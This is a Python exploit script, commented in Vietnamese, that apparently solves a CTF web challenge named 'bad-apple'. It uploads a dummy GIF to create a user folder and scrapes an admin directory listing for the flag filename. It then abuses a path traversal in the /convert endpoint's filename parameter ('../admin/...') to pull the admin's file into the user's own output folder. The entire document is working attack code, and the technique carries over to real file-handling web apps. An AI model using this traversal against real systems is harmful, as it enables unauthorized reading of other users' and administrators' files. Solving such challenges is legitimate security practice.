import requests
import re
import io

# URL của bài CTF
BASE_URL = "https://bad-apple.tamuctf.com"

def exploit():
    session = requests.Session()

    # Bước 1: Lấy user_id
    print("[*] Đang khởi tạo session...")
    session.get(BASE_URL)
    user_id = session.cookies.get('user_id')
    print(f"[+] User ID của bạn: {user_id}")

    # Bước 2: UPLOAD MỒI - Quan trọng để tạo thư mục trên server
    print("[*] Đang upload file mồi để tạo thư mục người dùng...")
    dummy_file = io.BytesIO(b"GIF89a\x01\x00\x01\x00\x80\x00\x00\x00\x00\x00\xff\xff\xff!\xf9\x04\x01\x00\x00\x00\x00,\x00\x00\x00\x00\x01\x00\x01\x00\x00\x02\x01D\x00;")
    session.post(f"{BASE_URL}/upload", files={'file': ('dummy.gif', dummy_file)})

    # Bước 3: Tìm tên file flag ngẫu nhiên
    print("[*] Đang quét thư mục admin...")
    res_admin = session.get(f"{BASE_URL}/browse/admin/")
    flag_file = re.search(r'[a-f0-9]+-flag\.gif', res_admin.text)
    
    if not flag_file:
        print("[-] Không tìm thấy file flag. Hãy kiểm tra lại /browse/admin/")
        return
    
    flag_filename = flag_file.group(0)
    print(f"[+] Đã thấy file flag: {flag_filename}")

    # Bước 4: Khai thác Path Traversal qua /convert
    print("[*] Đang thực hiện chuyển đổi (Path Traversal)...")
    params = {
        'user_id': user_id,
        'filename': f"../admin/{flag_filename}"
    }
    
    # Gửi request convert và đợi server xử lý
    response = session.get(f"{BASE_URL}/convert", params=params)
    
    if response.status_code == 200:
        safe_name = flag_filename.replace(".gif", "")
        final_url = f"{BASE_URL}/static/frames/{user_id}/{safe_name}/frame_0001.png"
        print("\n" + "="*60)
        print("[SUCCESS] Khai thác hoàn tất!")
        print(f"Thư mục chứa các frame flag:")
        print(f"{BASE_URL}/static/frames/{user_id}/{safe_name}/")
        print(f"\nXem trực tiếp frame đầu tiên tại:\n{final_url}")
        print("="*60)
    else:
        print(f"[-] Lỗi khi convert: {response.status_code}")

if __name__ == "__main__":
    exploit()